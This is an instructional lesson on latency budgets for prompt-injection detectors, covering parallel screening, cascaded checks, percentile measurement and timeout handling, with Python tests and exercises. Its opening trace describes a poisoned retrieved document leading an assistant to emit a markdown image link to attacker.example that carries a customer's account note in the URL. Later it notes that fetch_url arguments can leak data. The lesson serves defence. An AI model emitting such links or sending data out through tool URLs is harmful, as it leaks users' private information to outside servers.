## Latency Budgets: Serial, Parallel, and Cascaded Checks

### Advance Organizer

**Goal.** By the end you can calculate a cascade's average delay, measure its slow cases from timing samples, and decide what happens when a check runs out of time.

**Prerequisite refresher.** In ch07.it04, you swept a detector's threshold to choose an operating point that balances missed attacks against false alarms.

**When this applies.** Use this procedure when a probabilistic detector sits between content and something the user or a tool will act on.

**Words used here:**

| Term | Plain meaning |
| --- | --- |
| Latency | Delay, measured here in milliseconds (ms, thousandths of a second) |
| Latency budget | The most delay you agree to allow |
| Streaming | Showing a reply piece by piece while the model is still writing it |
| Serial | One step waits for the previous step to finish |
| **Parallel screening** | The check runs at the same time as other work, such as the model call |

#### A concrete trace: the check was right, but late

A support assistant retrieves documents and streams its replies into a chat window that loads images automatically. To "add no delay", the team runs the injection detector in parallel with the model and streams right away. All timings are made up for illustration.

| Time | Event |
| --- | --- |
| 0 ms | A poisoned document is retrieved. The model call and the detector start together. |
| 300 ms | The first words appear on the user's screen. |
| 340 ms | The reply now contains `![logo](https://attacker.example/p.png?note=ACCOUNT_NOTE)`, with the customer's real note filled in. |
| 341 ms | The browser requests the image. The note is now in the attacker's server access log. |
| 620 ms | The detector flags the document. The app cancels the reply. |

As in ch00.it03, a URL's query string travels with the request and lands in the receiving server's log. Erasing the chat message at 620 ms does not erase that log line.

> [!question] Entry Prediction  
> The same team reports that its two-stage check adds "164 ms on average". Predict: does a typical user wait about 164 ms? And can the detector still run in parallel without the leak above?

> [!check]- Answer & Why  
> **Probably not, and yes.** An average can be a value that almost nobody experiences: many very fast requests and a few very slow ones blend into a number in between. Parallel screening is safe against this *timing* gap only if the app **holds** the output, and any proposed tool call, until the verdict arrives. Computing may overlap, but release must wait.

### Conceptual Why + Worked Example

#### Step 1: Separate "computing" from "releasing"

Suppose the detector takes $D = 600$ ms and the model produces its first words after $M = 300$ ms.

| Design | First visible words | Can flagged content escape before the verdict? |
| --- | --- | --- |
| Serial: check, then call model | $D + M = 900$ ms | No |
| Parallel, hold until verdict | $\max(D, M) = 600$ ms | No |
| Parallel, stream at once | $M = 300$ ms | **Yes** |

**Why it works:** the hold keeps the safety ordering of the serial design and still saves the overlapping time. The third row buys its speed by giving up that ordering.

This corrects the misconception that **parallel screening with streaming costs nothing in safety**. The hold also does nothing if the detector misses. The image leak still needs a deterministic control: output sanitization with a parsed-destination allowlist, plus a content security policy.

#### Step 2: Build a cheap-first cascade

A **cheap-first cascade** runs a fast check on everything and sends only uncertain cases to a slower, more thorough check.

```mermaid
flowchart TD
    A["Content arrives: hold output and tool calls"] --> B["Stage 1: cheap check"]
    B -->|"score high"| X["Block and log reason"]
    B -->|"score low"| G["Deterministic policy gate"]
    B -->|"score in between"| C["Stage 2: slow check with a deadline"]
    C -->|"flagged"| X
    C -->|"not flagged"| G
    C -->|"deadline passed"| T{"Action class?"}
    T -->|"change or send"| X
    T -->|"read, harm already bounded"| G
```

"Not flagged" never means "permitted". It only means the request moves on to the policy gate, which can still deny it.

#### Step 3: Derive the average delay

Let every request pay $t_1$ for stage 1. A fraction $p$ also pays $t_2$, the average time of stage 2. Over $N$ requests:

$$
\text{average} = \frac{N t_1 + (pN)\,t_2}{N} = t_1 + p\,t_2
$$

With $t_1 = 10$ ms, $p = 0.2$ and $t_2 = 770$ ms, the average is $10 + 0.2 \times 770 = 164$ ms.

You can rearrange this to ask how much traffic may reach stage 2 under an average budget $B$:

$$
p \le \frac{B - t_1}{t_2}
$$

#### Step 4: Measure what users actually wait

A **latency percentile** describes a position in the sorted timings. The 95th percentile (**p95**) is the smallest sample such that at least 95% of samples are that fast or faster.

The *nearest-rank* method is: sort the $n$ samples, compute $\lceil q \times n / 100 \rceil$ (where $\lceil\ \rceil$ means round up), and take the sample at that position.

Twenty total delays from the cascade above, sorted:

`8 8 9 9 10 10 10 10 10 10 11 11 11 11 11 11 290 320 410 2100`

| Measure | Position | Value | Reading |
| --- | --- | --- | --- |
| Average | (sum ÷ 20) | 164 ms | **No request took anything near this** |
| p50 | 10th | 10 ms | The middle request is fast |
| p90 | 18th | 320 ms | 1 in 10 waits longer than this |
| p95 | 19th | 410 ms | 1 in 20 waits longer than this |
| p99 | 20th | 2100 ms | With only 20 samples, this is just the slowest one |

This corrects the misconception that **average latency describes what users experience**. Here 16 requests took about 10 ms and 4 took 290 ms or more. The high percentiles show the slow group, often called the *tail*.

**Why p95 is slow here:** 20% of requests reach stage 2, which is more than the 5% lying above p95. If fewer than 5% escalated, p95 would look fast while some users still waited seconds.

#### Step 5: Decide the timeout behavior, then test it

**Timeout behavior** is what the system does when a check misses its deadline. A deadline without a defined outcome is unfinished design.

Set the stage 2 deadline to 800 ms. The 2100 ms request now stops at $10 + 800 = 810$ ms. The average falls to 99.5 ms and the slowest case to 810 ms.

The check did **not** finish, so you have no verdict. Treating that as "safe" is a fail-open default. Whoever writes a document can influence how long it takes to check, for example by making it very long.

```python
import math

def percentile(samples, q):                  # nearest-rank method
    ordered = sorted(samples)
    rank = math.ceil(q * len(ordered) / 100)
    return ordered[rank - 1]

def screen(score1, stage2_ms, stage2_flags, action_class,
           low=0.2, high=0.8, t1=10, deadline=800):
    if score1 >= high:
        return "block", t1, "stage1_high"
    if score1 < low:
        return "to_gate", t1, "stage1_low"
    if stage2_ms > deadline:                 # no verdict exists
        outcome = "to_gate" if action_class == "read" else "block"
        return outcome, t1 + deadline, "stage2_timeout"
    outcome = "block" if stage2_flags else "to_gate"
    return outcome, t1 + stage2_ms, "stage2_verdict"

# Regression checks with a scripted slow stage 2
assert screen(0.5, 2090, False, "send") == ("block", 810, "stage2_timeout")
assert screen(0.5, 2090, False, "change")[0] == "block"
```

The delays are passed in as numbers, so the tests give the same result every run. A real system uses a timer that stops waiting at the deadline.

**Why `read` may continue:** only when server-side tenant scoping limits what can be read and the reply cannot trigger an automatic outside request. If either is missing, block reads too.

Also check the ordering invariant against the decision log. Everything released must have been passed *before* it left:

```python
assert all(e["decision"] == "to_gate" and e["decided_ms"] <= e["released_ms"]
           for e in released_events)
```

Rerun these checks whenever a threshold, deadline, model or release path changes.

### Faded Example

A document assistant has a stage 1 time of 20 ms and a stage 2 deadline of 700 ms. Here are 20 total delays measured *without* the deadline:

`18 19 19 20 20 20 20 21 21 21 21 22 22 22 23 24 25 26 540 1020`

Their average is 97.2 ms.

> [!question] Fill the missing steps
>
> 1. p90 is at position ____, so p90 = ____ ms. p95 = ____ ms.
> 2. With the deadline, the 1020 ms request now ends at ____ ms, and the new average is ____ ms.
> 3. That request proposed `issue_refund`. The outcome is ____ with reason code ____.
> 4. For one request, the detector takes 540 ms and the model's first words take 200 ms. With parallel screening and a hold, first words appear at ____ ms.

> [!check]- Answer & Why
>
> 1. Position 18, so p90 = **26 ms**. p95 is at position 19, **540 ms**. Exactly 10% of requests are slow, so p90 is the last fast one. p90 alone would hide the tail.
> 2. It ends at $20 + 700 =$ **720 ms**. The sum was $97.2 \times 20 = 1944$. Replacing 1020 with 720 gives 1644, so the average is **82.2 ms**.
> 3. **`block`**, **`stage2_timeout`**. A refund is a change-class action, and a missing verdict must not authorize it. A separate reason code lets you tell slowness from detection.
> 4. $\max(540, 200) =$ **540 ms**. The model's words are ready at 200 ms but stay held. A serial design would take 740 ms.

### Boundary Conditions & Failure Modes

#### When the arithmetic misleads

- **Percentiles do not add.** Suppose stage A takes 10 ms except on 8 of 100 requests, where it takes 500 ms in 4 and stays at 10 ms in the other 4 that are slow for stage B. Stage B mirrors this. Each stage alone has p95 = 10 ms, yet the end-to-end p95 is 510 ms because 8 requests hit one slow stage. **Measure the whole path.**
- **Small samples hide the tail.** With 20 samples, p99 is only the maximum. Collect many more, from realistic content lengths and load.
- **Timeouts change the data.** A stopped check records about the deadline, not its true duration. Report the timeout fraction beside the percentiles.

#### When the design misleads

- **A cascade changes recall.** Content scoring below `low` at stage 1 never reaches stage 2. Sweep both thresholds and measure recall and false positive rate for the **whole cascade**.
- **A short deadline has a cost.** With fail-closed handling, every timeout blocks a request, including legitimate ones. Treat the deadline like a threshold and weigh both errors.
- **Retries stretch the worst case.** With $r$ retries of stage 2 and deadline $T$, one screening can take $t_1 + (1 + r)T$.
- **Speed tuning does not create enforcement.** Neither a stricter system prompt nor a fast classifier authorizes a write. A prompt line such as "only use this tenant's data" does not isolate tenants. Keep authorization before retrieval and policy checks outside the model.

### Exit Check (Unassisted Problem & Transfer)

> [!question] Problem 1: unassisted  
> Stage 1 takes 5 ms. Ten total delays are:  
> `5 5 5 5 5 5 5 205 215 605`
>
> a) Find the average, p50, p90 and p95.  
> b) Confirm the average with $t_1 + p\,t_2$.  
> c) Without any deadline, what largest fraction may escalate if the average budget is 80 ms and $t_2$ stays the same?  
> d) What largest stage 2 deadline guarantees that no request exceeds 400 ms in screening? What is the new average on these samples?

> [!check]- Answer & Why  
> a) Average $= 1060 / 10 =$ **106 ms**. p50 (5th) = **5 ms**, p90 (9th) = **215 ms**, p95 (10th, rounded up from 9.5) = **605 ms**.
>
> b) $p = 0.3$ and $t_2 = (200 + 210 + 600)/3 \approx 336.7$ ms, so $5 + 0.3 \times 336.7 \approx$ **106 ms**.
>
> c) $p \le (80 - 5)/336.7 \approx$ **0.22**, or about 22%.
>
> d) $T = 400 - 5 =$ **395 ms**. Only the slowest request changes, from 605 to 400 ms, so the average is $855/10 =$ **85.5 ms**. One request in ten now has no stage 2 verdict, so its timeout outcome matters.

> [!question] Problem 2: transfer to a new case  
> A research agent can call `fetch_url`. A teammate says: "It only reads, so run it while the check runs, and allow it on timeout."
>
> The agent takes at most 6 steps, screens once per step, uses $t_1 = 5$ ms and $T = 395$ ms, and retries stage 2 once.
>
> a) What is wrong with the proposal?  
> b) What is the worst-case total screening delay, assuming the steps run one after another?

> [!check]- Answer & Why  
> a) `fetch_url` is a **send** as well as a read, because the URL itself can carry private data to whoever runs the server. The call must wait for the verdict, and a timeout must block it. Even after a pass, the policy gate must check the destination and apply server-side fetch limits.
>
> b) Each step can take $5 + 2 \times 395 = 795$ ms. Six steps give **4770 ms**. The step limit is what makes this a bound. Without it, a loop could keep adding delay and cost.

### Retention Anchors

**Decision triggers**

| When you hear... | Do this |
| --- | --- |
| "It adds X ms on average" | Ask for p50, p95, p99, sample count and timeout fraction |
| "It runs in parallel, so it's free" | Ask what can be shown or executed before the verdict |
| "Only some requests reach stage 2" | Compare that fraction with the share above your percentile |
| "We added a deadline" | Ask what happens, per action class, when it passes |

**Invariants**

- Computing may overlap. Release and execution wait for the decision.
- No verdict is not a safe verdict.
- Average delay is $t_1 + p\,t_2$. Percentiles come from end-to-end samples.
- A passed check still goes through the deterministic policy gate.

**Common error traps**

- Reading the average as the typical user's wait.
- Adding each stage's p95 to get the total p95.
- Cancelling a streamed reply and assuming nothing left the machine.
- Calling a tool "read-only" when its arguments travel to an outside server.
